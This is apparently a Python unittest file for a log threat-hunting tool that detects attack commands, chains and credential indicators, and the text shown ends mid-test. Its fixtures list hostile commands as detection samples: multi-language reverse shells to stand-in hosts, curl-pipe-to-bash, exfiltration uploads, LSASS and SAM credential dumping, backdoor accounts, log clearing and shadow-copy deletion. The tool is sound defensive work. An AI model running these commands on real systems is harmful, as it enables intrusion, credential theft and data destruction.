"""Unit and end-to-end tests for `motlhala trace` IOC extraction, sequences, provenance, and reports."""

from __future__ import annotations

import base64
import csv
import gzip
import json
import os
import subprocess
import sys
import tempfile
import unittest

_SRC_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "src"))
if _SRC_DIR not in sys.path:
    sys.path.insert(0, _SRC_DIR)

from motlhala import log_hunt, trace_hunt, trace_report, trace_rules


class TestTraceHunt(unittest.TestCase):
    def test_builtin_categories_hosts_creds_and_redaction(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_cat_") as tmp:
            log_p = os.path.join(tmp, "cmd.log")
            lines = [
                "2026-12-01 10:00:00 whoami && ip addr",
                "2026-12-01 10:00:30 ldapsearch -x -h dc01.corp.local -b dc=corp,dc=local",
                "2026-12-01 10:01:00 cat /etc/shadow",
                "2026-12-01 10:01:30 grep password /opt/app/.env",
                "2026-12-01 10:02:00 ssh admin@10.10.10.50",
                "2026-12-01 10:02:30 telnet 10.10.10.51 23",
                "2026-12-01 10:03:00 PGPASSWORD=SuperSecret123 psql -h db01.corp.local -U postgres",
                "2026-12-01 10:03:30 mysql -h 10.10.10.52 -u root -pMySqlPass99",
                "2026-12-01 10:04:00 bash -i >& /dev/tcp/198.51.100.7/4444 0>&1",
                "2026-12-01 10:04:30 curl -H 'Authorization: Bearer tok_live_secret' https://api.evil.invalid/upload",
                "2026-12-01 10:05:00 nmap -sV 10.10.10.0/24",
                "2026-12-01 10:05:30 impacket-secretsdump corp/svc_admin:Winter2026!@10.10.10.10",
                "2026-12-01 10:06:00 python3 /tmp/custom_marker_xyz.py --ping 127.0.0.1",
                "2026-12-01 10:06:30 ssh user@web01.corp.local",
            ]
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(lines) + "\n")

            rep = trace_hunt.run_trace(
                [f"web01.corp.local:app={log_p}"],
                keywords=["custom_marker_xyz"],
                redact_creds=False,
            )
            rule_ids = {f.rule_id for f in rep.findings}
            for expected_rule in (
                "enum_identity",
                "enum_network",
                "enum_ad_ldap",
                "cred_sensitive_files",
                "cred_config_search",
                "cmd_ssh",
                "cmd_telnet",
                "cmd_psql",
                "cmd_mysql",
                "cmd_dev_tcp",
                "cmd_curl_wget",
                "cmd_nmap",
                "cmd_impacket",
                "host_lateral_movement",
                "cred_inline_secret",
                "kw_1",
            ):
                self.assertIn(expected_rule, rule_ids, f"Missing rule {expected_rule} in {sorted(rule_ids)}")

            # Self host (web01.corp.local) and loopback (127.0.0.1) must be excluded from additional_hosts
            host_keys_low = {h.lower() for h in rep.additional_hosts}
            self.assertNotIn("web01.corp.local", host_keys_low)
            self.assertNotIn("127.0.0.1", host_keys_low)
            for pivot in ("10.10.10.50", "10.10.10.51", "10.10.10.52", "10.10.10.10", "dc01.corp.local", "db01.corp.local"):
                self.assertIn(pivot, host_keys_low, f"Missing pivot host {pivot} in {sorted(host_keys_low)}")

            # Credentials extracted
            cred_joined = " | ".join(c["indicator"] for c in rep.compromised_creds)
            self.assertIn("SuperSecret123", cred_joined)
            self.assertIn("tok_live_secret", cred_joined)

            # Redaction masks secret values
            rep_red = trace_hunt.run_trace(
                [f"web01.corp.local:app={log_p}"],
                redact_creds=True,
            )
            red_joined = " | ".join(c["indicator"] for c in rep_red.compromised_creds)
            self.assertIn("<REDACTED>", red_joined)
            self.assertNotIn("SuperSecret123", red_joined)
            self.assertNotIn("tok_live_secret", red_joined)
            self.assertNotIn("MySqlPass99", red_joined)

    def test_sequence_cred_to_curl_and_host_window_isolation(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_seq_") as tmp:
            log_p = os.path.join(tmp, "seq.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            "2026-12-01 12:00:00 grep -i password /var/www/app/config.php",
                            "2026-12-01 12:04:00 curl -u admin:S3cret! https://c2.invalid/api/data",
                        ]
                    )
                    + "\n"
                )
            rep = trace_hunt.run_trace([f"app01:sh={log_p}"], window_override=600.0)
            seq_chains = [c for c in rep.chains if c.kind == "sequence" and "HTTP" in c.title]
            self.assertGreaterEqual(len(seq_chains), 1, rep.chains)
            self.assertEqual(len(seq_chains[0].nodes), 2)
            self.assertEqual(seq_chains[0].nodes[0].stage, "cred_access")
            self.assertEqual(seq_chains[0].nodes[1].stage, "http_with_creds")

            # Tight 60s window must prevent 4-minute sequence match
            rep_tight = trace_hunt.run_trace([f"app01:sh={log_p}"], window_override=60.0)
            self.assertFalse(any(c.kind == "sequence" and "HTTP" in c.title for c in rep_tight.chains))

            # Cross-host isolation check
            h1 = os.path.join(tmp, "h1.log")
            h2 = os.path.join(tmp, "h2.log")
            with open(h1, "w", encoding="utf-8") as fh:
                fh.write("2026-12-01 12:00:00 cat /opt/app/.env\n")
            with open(h2, "w", encoding="utf-8") as fh:
                fh.write("2026-12-01 12:02:00 curl -u ops:Pass99 https://target.invalid/\n")

            rep_iso = trace_hunt.run_trace([f"web01:s1={h1}", f"web02:s2={h2}"])
            self.assertFalse(any(c.kind == "sequence" and "HTTP" in c.title for c in rep_iso.chains))

            rep_cross = trace_hunt.run_trace([f"web01:s1={h1}", f"web02:s2={h2}"], cross_host=True)
            self.assertTrue(any(c.kind == "sequence" and "HTTP" in c.title for c in rep_cross.chains))

    def test_backward_provenance_ldap_py_with_archive_hop(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_prov_") as tmp:
            log_p = os.path.join(tmp, "audit.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            "2026-12-02 09:00:00 wget http://198.51.100.20/tools.zip -O /tmp/tools.zip",
                            "2026-12-02 09:01:00 unzip /tmp/tools.zip -d /tmp/ && ls /tmp/ldap.py",
                            "2026-12-02 09:02:00 chmod +x /tmp/ldap.py",
                            "2026-12-02 09:03:00 python3 /tmp/ldap.py -u svc -h 10.20.30.40",
                            "2026-12-02 09:04:00 rm -f /tmp/ldap.py",
                        ]
                    )
                    + "\n"
                )
            rep = trace_hunt.run_trace([f"srv01:bash={log_p}"], trace_targets=["ldap.py"], lookback_seconds=3600.0)
            prov = [c for c in rep.chains if c.kind == "provenance" and c.target == "ldap.py"]
            self.assertEqual(len(prov), 1, rep.chains)
            stages = [n.stage for n in prov[0].nodes]
            self.assertEqual(stages, ["download", "extract", "stage_perm", "execute", "delete_cleanup"])
            # All 5 distinct events must be linked into findings so CSV contains the full origin story
            linked = [f for f in rep.findings if prov[0].chain_id in f.chain_ids]
            self.assertEqual({f.event.line_no for f in linked}, {1, 2, 3, 4, 5})

    def test_expandable_json_rules_and_python_plugin(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_ext_") as tmp:
            json_p = os.path.join(tmp, "custom.json")
            with open(json_p, "w", encoding="utf-8") as fh:
                fh.write(trace_rules.dump_example_rule_pack())

            bad_json_p = os.path.join(tmp, "bad.json")
            with open(bad_json_p, "w", encoding="utf-8") as fh:
                json.dump({"finding_rules": [{"id": "bad_re", "patterns": ["[unclosed"]}]}, fh)

            plugin_p = os.path.join(tmp, "my_plugin.py")
            with open(plugin_p, "w", encoding="utf-8") as fh:
                fh.write(trace_rules.dump_example_plugin())

            reg = trace_rules.RuleRegistry()
            reg.load_rules_path(json_p)
            reg.load_rules_path(plugin_p)
            self.assertIn("custom_ldap_tool", {r.id for r in reg.finding_rules})
            self.assertIn("plugin_tmp_python", {r.id for r in reg.finding_rules})
            self.assertIn("custom_config_to_ldap", {s.id for s in reg.sequence_rules})
            self.assertIn("plugin_cred_to_tmp_python", {s.id for s in reg.sequence_rules})

            with self.assertRaises(ValueError):
                reg.load_json_file(bad_json_p)

            log_p = os.path.join(tmp, "plugin.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-03 10:00:00 python3 /tmp/helper.py\n")
            rep = trace_hunt.run_trace([log_p], registry=reg)
            self.assertEqual([f.rule_id for f in rep.findings], ["plugin_tmp_python"])
            self.assertIn("/tmp/script.py", rep.findings[0].entities.get("artifacts", []))

    def test_base64_payload_gz_and_csv_ingestion(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_b64_") as tmp:
            b64_cmd = base64.b64encode(b"bash -i >& /dev/tcp/198.51.100.99/9001 0>&1").decode("ascii")
            gz_p = os.path.join(tmp, "enc.log.gz")
            with gzip.open(gz_p, "wt", encoding="utf-8") as fh:
                fh.write(f"2026-12-04 08:00:00 runner payload={b64_cmd}\n")

            rep = trace_hunt.run_trace([f"app02:gz={gz_p}"], decode_b64=True)
            self.assertIn("cmd_dev_tcp", {f.rule_id for f in rep.findings})
            self.assertIn("198.51.100.99", rep.additional_hosts)

            rep_no_b64 = trace_hunt.run_trace([f"app02:gz={gz_p}"], decode_b64=False)
            self.assertNotIn("cmd_dev_tcp", {f.rule_id for f in rep_no_b64.findings})

            # Ingest saved CSV export
            csv_in = os.path.join(tmp, "saved.csv")
            with open(csv_in, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["hostname", "source", "file", "line_no", "ts", "keyword", "match", "line"])
                w.writerow(["db01", "audit", "a.log", 1, "2026-12-04 09:00:00", "k", "nmap", "nmap -p 445 10.0.0.5"])
            rep_csv = trace_hunt.run_trace([csv_in])
            self.assertIn("cmd_nmap", {f.rule_id for f in rep_csv.findings})
            self.assertIn("10.0.0.5", rep_csv.additional_hosts)

    def test_outputs_csv_typst_markdown_and_cli_e2e(self) -> None:
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR

        for flag, token in (
            ("--list-rules", "seq_cred_to_curl"),
            ("--print-rule-schema", "custom_ldap_tool"),
            ("--print-plugin-template", "def register("),
            ("--print-typst-style", "theme-overrides"),
        ):
            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", flag],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertIn(token, p.stdout)

        with tempfile.TemporaryDirectory(prefix="mh_trace_e2e_") as tmp:
            log_p = os.path.join(tmp, "hunt.log")
            style_p = os.path.join(tmp, "my_style.typ")
            csv_p = os.path.join(tmp, "out.csv")
            typ_p = os.path.join(tmp, "out.typ")
            md_p = os.path.join(tmp, "out.md")
            json_p = os.path.join(tmp, "out.json")
            xlsx_p = os.path.join(tmp, "out.xlsx")

            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            '2026-12-05 14:00:00 cat /srv/app/.env # comment with $dollar and "quotes" \\slash',
                            "2026-12-05 14:01:00 curl -u bob:SecretPW https://exfil.invalid/drop",
                            "2026-12-05 14:02:00 tee /tmp/ldap.py",
                            "2026-12-05 14:03:00 python3 /tmp/ldap.py",
                        ]
                    )
                    + "\n"
                )
            with open(style_p, "w", encoding="utf-8") as fh:
                fh.write(trace_report.dump_example_typst_style())

            p_run = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    f"web01:sh={log_p}",
                    "-k", "ldap.py",
                    "--redact-creds",
                    "-o", csv_p,
                    "--typst", typ_p,
                    "--typst-style", style_p,
                    "--md", md_p,
                    "--json", json_p,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_run.returncode, 0, p_run.stderr)

            # CSV is readable by log_hunt
            reloaded = log_hunt.load_records_from_file(csv_p)
            self.assertGreaterEqual(len(reloaded), 4)

            # Typst is pure native (no @preview imports), imports custom style, and escapes quotes/slashes
            with open(typ_p, encoding="utf-8") as fh:
                typ_txt = fh.read()
            self.assertNotIn("@preview/", typ_txt)
            self.assertIn("trace-theme", typ_txt)
            self.assertIn('#import "my_style.typ": theme-overrides', typ_txt)
            self.assertIn("chain-card", typ_txt)
            self.assertIn("chain-arrow", typ_txt)
            self.assertIn('\\"quotes\\"', typ_txt)
            self.assertIn("\\\\slash", typ_txt)
            self.assertNotIn("SecretPW", typ_txt.split("== Credential Indicators")[1])

            # Markdown has summary, creds, chains, and Mermaid blocks
            with open(md_p, encoding="utf-8") as fh:
                md_txt = fh.read()
            self.assertIn("## Executive Summary", md_txt)
            self.assertIn("## Event Chains & Provenance", md_txt)
            self.assertIn("```mermaid", md_txt)
            self.assertIn("ORIGIN-001", md_txt)

            # JSON structure check
            with open(json_p, encoding="utf-8") as fh:
                jdata = json.load(fh)
            self.assertGreaterEqual(jdata["summary"]["total_chains"], 2)

    def test_tuned_reverse_shell_and_false_positive_suppression(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_revshell_") as tmp:
            tp_log = os.path.join(tmp, "revshell.log")
            tp_lines = [
                "2026-12-06 10:00:00 bash -i >& /dev/tcp/198.51.100.10/4444 0>&1",
                "2026-12-06 10:00:10 0<&196;exec 196<>/dev/tcp/198.51.100.11/4444; sh <&196 >&196 2>&196",
                "2026-12-06 10:00:20 exec 5<>/dev/tcp/c2.evil.invalid/9001; cat <&5 | while read line; do $line 2>&5 >&5; done",
                "2026-12-06 10:00:30 nc -e /bin/sh 198.51.100.12 4444",
                "2026-12-06 10:00:40 rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 198.51.100.13 4444 >/tmp/f",
                "2026-12-06 10:00:50 python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"198.51.100.14\",4444));pty.spawn(\"/bin/sh\")'",
                "2026-12-06 10:01:00 php -r '$sock=fsockopen(\"198.51.100.15\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
                "2026-12-06 10:01:10 socat TCP:198.51.100.16:4444 EXEC:/bin/sh",
                "2026-12-06 10:01:20 powershell -nop -c \"$c = New-Object System.Net.Sockets.TCPClient('198.51.100.17',4444);$s = $c.GetStream();\"",
                "2026-12-06 10:01:30 curl -fsSL https://c2.evil.invalid/install.sh | bash",
            ]
            with open(tp_log, "w", encoding="utf-8") as fh:
                fh.write("\n".join(tp_lines) + "\n")

            rep_tp = trace_hunt.run_trace([f"web01:sh={tp_log}"])
            dev_tcp_hits = [f for f in rep_tp.findings if f.rule_id == "cmd_dev_tcp"]
            rev_hits = [f for f in rep_tp.findings if f.rule_id == "cmd_reverse_shell"]
            self.assertEqual(len(dev_tcp_hits), 3, [f.event.text for f in dev_tcp_hits])
            self.assertGreaterEqual(len(rev_hits), 7, [f.event.text for f in rev_hits])
            self.assertIn("c2.evil.invalid", rep_tp.additional_hosts)

            fp_log = os.path.join(tmp, "benign.log")
            fp_lines = [
                "2026-12-06 11:00:00 cat < /dev/null > /dev/tcp/127.0.0.1/5432",
                "2026-12-06 11:00:10 echo ping > /dev/tcp/db.internal/3306",
                "2026-12-06 11:00:20 nc -zv 127.0.0.1 5432",
                "2026-12-06 11:00:30 app ERROR missing session id",
                "2026-12-06 11:00:40 dns WARN failed to resolve hostname",
                "2026-12-06 11:00:50 systemd[1]: Started MariaDB database server.",
                "2026-12-06 11:01:00 ssh connection closed by remote host",
                "2026-12-06 11:01:10 curl error 28: operation timed out",
                "2026-12-06 11:01:20 apt-get install -y nmap",
                "2026-12-06 11:01:30 auth failed password=invalid",
                "2026-12-06 11:01:40 config loaded password=****",
                "2026-12-06 11:01:50 worker WARN failed to connect to 10.0.0.5",
            ]
            with open(fp_log, "w", encoding="utf-8") as fh:
                fh.write("\n".join(fp_lines) + "\n")

            rep_fp = trace_hunt.run_trace([f"web01:app={fp_log}"])
            self.assertEqual(
                rep_fp.findings,
                [],
                [(f.rule_id, f.matched_text, f.event.text) for f in rep_fp.findings],
            )

    def test_cross_platform_revshells_atomic_and_sigma_rules(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_xplat_") as tmp:
            log_p = os.path.join(tmp, "xplat.log")
            lines = [
                # Cross-platform & Windows payloads from 0dayCTF/reverse-shell-generator
                "2026-12-07 10:00:00 powershell -c \"$s=New-Object Net.Sockets.TCPClient('198.51.100.20',443);$t=New-Object Net.Security.SslStream($s.GetStream());$t.AuthenticateAsClient('evil')\"",
                "2026-12-07 10:00:05 Invoke-ConPtyShell 198.51.100.21 4444",
                "2026-12-07 10:00:10 nc.exe -e cmd.exe 198.51.100.22 4444",
                "2026-12-07 10:00:15 node -e \"var net=require('net'),cp=require('child_process');\"",
                "2026-12-07 10:00:20 java -e \"r = Runtime.getRuntime(); p = r.exec(['/bin/bash','-c','...']); new Socket('198.51.100.23',4444)\"",
                "2026-12-07 10:00:25 groovy: Process p=new ProcessBuilder('cmd.exe').start(); Socket s=new Socket('198.51.100.24',4444)",
                "2026-12-07 10:00:30 go: c,_:=net.Dial('tcp','198.51.100.25:4444');cmd:=exec.Command('/bin/sh')",
                "2026-12-07 10:00:35 cs: new TcpClient('198.51.100.26',4444); new ProcessStartInfo('cmd.exe')",
                "2026-12-07 10:00:40 perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,\"198.51.100.27:4444\");open STDIN,\"<&\";'",
                "2026-12-07 10:00:45 ruby -rsocket -e 'f=TCPSocket.open(\"198.51.100.28\",4444).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
                "2026-12-07 10:00:50 lua -e \"local s=require('socket').tcp();s:connect('198.51.100.29',4444);io.popen('sh')\"",
                "2026-12-07 10:00:55 awk 'BEGIN {s = \"/inet/tcp/0/198.51.100.30/4444\";}'",
                "2026-12-07 10:01:00 openssl s_client -quiet -connect 198.51.100.31:443 | /bin/sh",
                "2026-12-07 10:01:05 zsh -c 'zmodload zsh/net/tcp && ztcp 198.51.100.32 4444'",
                "2026-12-07 10:01:10 sqlite3 /dev/null '.shell rm /tmp/f;mkfifo /tmp/f'",
                # Atomic Red Team & SigmaHQ rules
                "2026-12-07 10:02:00 mshta.exe http://evil.invalid/payload.hta",
                "2026-12-07 10:02:05 regsvr32.exe /s /u /i:http://evil.invalid/test.sct scrobj.dll",
                "2026-12-07 10:02:10 rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 640 C:\\Temp\\lsass.dmp full",
                "2026-12-07 10:02:15 bitsadmin /transfer myjob /download /priority normal http://evil.invalid/a.exe C:\\Temp\\a.exe",
                "2026-12-07 10:02:20 wmic process call create \"powershell.exe -ep bypass -nop -enc SQBFAFgA\"",
                "2026-12-07 10:02:25 w3wp.exe spawned cmd.exe /c whoami",
                "2026-12-07 10:02:30 reg save hklm\\sam C:\\Temp\\sam.hiv",
                "2026-12-07 10:02:35 ntdsutil \"ac i ntds\" \"ifm\" \"create full C:\\Temp\\ntds\"",
                "2026-12-07 10:02:40 schtasks /create /tn backdoor /tr C:\\Temp\\a.exe /sc onlogon",
                "2026-12-07 10:02:45 reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /d C:\\Temp\\a.exe",
                "2026-12-07 10:02:50 net user backdoor P@ssword123! /add",
                "2026-12-07 10:02:55 Set-MpPreference -DisableRealtimeMonitoring $true",
                "2026-12-07 10:03:00 wevtutil cl Security",
                "2026-12-07 10:03:05 vssadmin delete shadows /all /quiet",
                "2026-12-07 10:03:10 setenforce 0 && history -c && usermod -aG sudo svc",
                "2026-12-07 10:03:20 secretsdump.py corp/admin:Pass@10.10.10.10",
            ]
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(lines) + "\n")

            rep = trace_hunt.run_trace([f"win01:edr={log_p}"])
            rids = {f.rule_id for f in rep.findings}
            for expected in (
                "cmd_dev_tcp",
                "cmd_reverse_shell",
                "exec_windows_lolbins",
                "exec_powershell_suspicious",
                "exec_web_shell_spawn",
                "cred_dumping_tools",
                "persist_scheduled_task_cron",
                "persist_registry_account_service",
                "evasion_impair_defenses",
                "evasion_log_clearing",
            ):
                self.assertIn(expected, rids, f"Missing {expected} in {sorted(rids)}")

            # Verify every single cross-platform reverse shell line fired
            rev_or_dev = [f.event.line_no for f in rep.findings if f.rule_id in ("cmd_dev_tcp", "cmd_reverse_shell")]
            for line_no in range(1, 16):
                self.assertIn(line_no, rev_or_dev, f"Reverse shell line {line_no} missed: {lines[line_no - 1]}")

            # Verify new sequences triggered
            seq_ids = {c.title for c in rep.chains if c.kind == "sequence"}
            self.assertTrue(any("Persistence" in s for s in seq_ids), seq_ids)
            self.assertTrue(any("Defense Evasion" in s for s in seq_ids), seq_ids)

            # Verify benign Windows/Linux admin commands produce zero false positives
            benign_p = os.path.join(tmp, "benign_xplat.log")
            benign_lines = [
                "2026-12-07 11:00:00 powershell -Command Get-Date",
                "2026-12-07 11:00:05 reg query HKLM\\Software\\Microsoft\\Windows",
                "2026-12-07 11:00:10 sc query WinDefend",
                "2026-12-07 11:00:15 schtasks /query /fo table",
                "2026-12-07 11:00:20 python3 app.py --port 8000",
                "2026-12-07 11:00:25 node server.js",
                "2026-12-07 11:00:30 php artisan migrate",
                "2026-12-07 11:00:35 java -jar /opt/app/app.jar",
            ]
            with open(benign_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(benign_lines) + "\n")
            rep_b = trace_hunt.run_trace([f"win01:edr={benign_p}"])
            self.assertEqual(rep_b.findings, [], [(f.rule_id, f.event.text) for f in rep_b.findings])

    def test_privesc_exfil_cloud_tty_and_impact_rules(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_trace_full_") as tmp:
            log_p = os.path.join(tmp, "full.log")
            lines = [
                # Remaining revshell families
                "2026-12-08 09:00:00 haskell: import Network.Socket; import System.Process; callCommand \"/bin/sh\"",
                "2026-12-08 09:00:05 crystal: TCPSocket.new(\"198.51.100.40\",4444); Process.run(\"/bin/sh\")",
                "2026-12-08 09:00:10 v: net.dial_tcp(\"198.51.100.41:4444\"); os.execute(\"/bin/sh\")",
                "2026-12-08 09:00:15 cscript: new ActiveXObject('WScript.Shell').Run('cmd.exe')",
                "2026-12-08 09:00:20 powershell -c \"$c=New-Object Net.Sockets.TCPClient('198.51.100.42',4444);$e=New-Object System.Text.ASCIIEncoding\"",
                # Privesc (Linux + Windows)
                "2026-12-08 09:01:00 sudo -l && find / -perm -4000 2>/dev/null",
                "2026-12-08 09:01:05 docker run -v /:/host --privileged alpine chroot /host",
                "2026-12-08 09:01:10 fodhelper.exe ms-settings\\Shell\\Open\\command",
                "2026-12-08 09:01:15 PrintSpoofer.exe -i -c cmd.exe",
                # Cred access after privesc -> seq_privesc_to_cred_or_persist
                "2026-12-08 09:01:30 cat /etc/shadow",
                # Shell TTY upgrade & temp staging
                "2026-12-08 09:02:00 python3 -c 'import pty; pty.spawn(\"/bin/bash\")' && stty raw -echo",
                "2026-12-08 09:02:05 chmod +x /tmp/beacon && /tmp/beacon",
                "2026-12-08 09:02:10 echo Y3VybCBodHRwOi8vZXZpbA== | base64 -d | sh",
                # Staging & exfil -> seq_stage_to_exfil
                "2026-12-08 09:03:00 7z a -pSecretPass /tmp/loot.7z /etc/nginx",
                "2026-12-08 09:03:10 tar -czf /tmp/web.tar.gz /var/www/app",
                "2026-12-08 09:03:20 rclone copy /tmp/loot.7z mega:backup",
                "2026-12-08 09:03:25 curl -T /tmp/web.tar.gz https://drop.evil.invalid/upload",
                # Cloud & K8s
                "2026-12-08 09:04:00 curl http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                "2026-12-08 09:04:05 kubectl get secrets -A",
                # Impact / ransomware recovery inhibition
                "2026-12-08 09:05:00 wmic shadowcopy delete /nointeractive",
                "2026-12-08 09:05:05 bcdedit /set {default} recoveryenabled no",
                "2026-12-08 09:05:10 esxcli vm process kill --type=force --world-id=1234",
            ]
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(lines) + "\n")

            rep = trace_hunt.run_trace([f"srv01:audit={log_p}"])
            rids = {f.rule_id for f in rep.findings}
            for expected in (
                "cmd_reverse_shell",
                "privesc_linux_suid_sudo",
                "privesc_windows_uac_token",
                "exec_shell_tty_and_staging",
                "exfil_archive_staging",
                "exfil_transfer_tools",
                "cloud_metadata_k8s_creds",
                "impact_ransomware_recovery",
            ):
                self.assertIn(expected, rids, f"Missing {expected} in {sorted(rids)}")

            # All 5 extra reverse-shell families fired
            rev_lines = {f.event.line_no for f in rep.findings if f.rule_id == "cmd_reverse_shell"}
            for ln in range(1, 6):
                self.assertIn(ln, rev_lines, f"Extra revshell line {ln} missed: {lines[ln - 1]}")

            # Both new sequences fired
            seq_titles = {c.title for c in rep.chains if c.kind == "sequence"}
            self.assertTrue(any("Privilege Escalation" in t for t in seq_titles), seq_titles)
            self.assertTrue(any("Exfiltration" in t for t in seq_titles), seq_titles)

            # Benign commands must not false-positive
            benign_p = os.path.join(tmp, "benign_full.log")
            benign_lines = [
                "2026-12-08 10:00:00 ls -la /tmp/foo",
                "2026-12-08 10:00:05 tar -tzf app.tar.gz",
                "2026-12-08 10:00:10 docker ps -a",
                "2026-12-08 10:00:15 kubectl get pods -n default",
                "2026-12-08 10:00:20 chmod 644 /tmp/file.txt",
                "2026-12-08 10:00:25 curl -s https://example.com/health",
            ]
            with open(benign_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(benign_lines) + "\n")
            rep_b = trace_hunt.run_trace([f"srv01:app={benign_p}"])
            unexpected = [
                (f.rule_id, f.event.text)
                for f in rep_b.findings
                if f.rule_id != "cmd_curl_wget"  # curl https://... is expected under cmd_curl_wget
            ]
            self.assertEqual(unexpected, [], unexpected)

    def test_custom_csv_column_mapping_flags(self) -> None:
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_trace_csvcols_") as tmp:
            edr_csv = os.path.join(tmp, "edr_export.csv")
            out_csv = os.path.join(tmp, "trace_out.csv")
            out_typ = os.path.join(tmp, "trace_out.typ")
            out_md = os.path.join(tmp, "trace_out.md")

            with open(edr_csv, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["LoggedAt", "Endpoint", "LogChannel", "NoiseColumn", "CmdText", "ParentCmd"])
                w.writerow([
                    "2026-12-06T09:00:00Z", "srv-web01", "DeviceProcessEvents",
                    "whoami && cat /etc/shadow", "grep password /opt/app/.env", "bash",
                ])
                w.writerow([
                    "2026-12-06T09:02:00Z", "srv-web01", "DeviceProcessEvents",
                    "nmap 10.99.99.99", "curl -u ops:Pass123 https://c2.invalid/upload", "bash",
                ])
                w.writerow([
                    "2026-12-06T09:03:00Z", "srv-web01", "DeviceProcessEvents",
                    "telnet 10.88.88.88", "wget http://198.51.100.12/ldap.py -O /tmp/ldap.py", "sh",
                ])
                w.writerow([
                    "2026-12-06T09:04:00Z", "srv-web01", "DeviceProcessEvents",
                    "impacket-psexec", "python3 /tmp/ldap.py -h 10.20.30.40", "bash",
                ])
                # Out-of-window row to verify --from/--to uses --ts-col
                w.writerow([
                    "2026-12-01T01:00:00Z", "srv-web01", "DeviceProcessEvents",
                    "old_noise", "nmap -sV 10.50.50.50", "bash",
                ])

            # 1. Multi-column --event-col ignores NoiseColumn and preserves host/source/ts
            p_ok = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", edr_csv,
                    "--ts-col", "loggedat",
                    "--host-col", "endpoint",
                    "--source-col", "logchannel",
                    "--event-col", "CmdText,ParentCmd",
                    "--from", "2026-12-06T00:00:00Z",
                    "--to", "2026-12-06T23:59:59Z",
                    "--trace", "ldap.py",
                    "--utc",
                    "-o", out_csv, "--typst", out_typ, "--md", out_md,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ok.returncode, 0, p_ok.stderr)

            with open(out_csv, encoding="utf-8", newline="") as fh:
                rows = list(csv.DictReader(fh))
            rule_ids = {r["rule_id"] for r in rows}
            # NoiseColumn decoys must NOT trigger
            self.assertNotIn("enum_identity", rule_ids)
            self.assertNotIn("cred_sensitive_files", rule_ids)
            self.assertNotIn("cmd_telnet", rule_ids)
            self.assertNotIn("cmd_impacket", rule_ids)
            # Out-of-window row must be filtered out
            self.assertNotIn("cmd_nmap", rule_ids)
            # Real events in CmdText/ParentCmd must be captured with mapped host, source, and ts
            self.assertIn("cred_config_search", rule_ids)
            self.assertIn("cmd_curl_wget", rule_ids)
            self.assertTrue(all(r["hostname"] == "srv-web01" for r in rows))
            self.assertTrue(all(r["source"] == "DeviceProcessEvents" for r in rows))
            self.assertTrue(all(r["ts"].startswith("2026-12-06 ") for r in rows))
            self.assertTrue(any("ORIGIN-001" in r["chain_ids"] for r in rows))
            self.assertTrue(any("SEQ-" in r["chain_ids"] for r in rows))

            # 2. Single --event-col passes raw cell value without 'CmdText=' prefix
            rep_single = trace_hunt.run_trace(
                [edr_csv],
                ts_col="LoggedAt",
                host_col="Endpoint",
                source_col="LogChannel",
                event_cols=["CmdText"],
                output_tz="UTC",
            )
            self.assertTrue(rep_single.findings)
            self.assertFalse(any(f.event.text.startswith("CmdText=") for f in rep_single.findings))

            # 3. Misspelled --ts-col or --event-col fails fast (rc=2) listing headers
            for bad_flag, bad_val in (("--ts-col", "NoSuchTime"), ("--event-col", "NoSuchCmd")):
                p_bad = subprocess.run(
                    [sys.executable, "-B", "-m", "motlhala", "trace", edr_csv, bad_flag, bad_val],
                    capture_output=True, text=True, env=env,
                )
                self.assertEqual(p_bad.returncode, 2, (bad_flag, p_bad.stdout, p_bad.stderr))
                self.assertIn("LoggedAt", p_bad.stderr)
                self.assertIn("CmdText", p_bad.stderr)

    def test_expanded_atomic_and_sigma_rule_library(self) -> None:
        from motlhala import trace_rules

        reg = trace_rules.build_default_registry()
        self.assertGreaterEqual(len(reg.finding_rules), 120, f"Only {len(reg.finding_rules)} finding rules")
        self.assertGreaterEqual(len(reg.sequence_rules), 14, f"Only {len(reg.sequence_rules)} sequence rules")

        # Uniqueness, severity validity, ATT&CK tags, and prefilters on new granular rules
        seen_ids = set()
        valid_sevs = {"low", "medium", "high", "critical"}
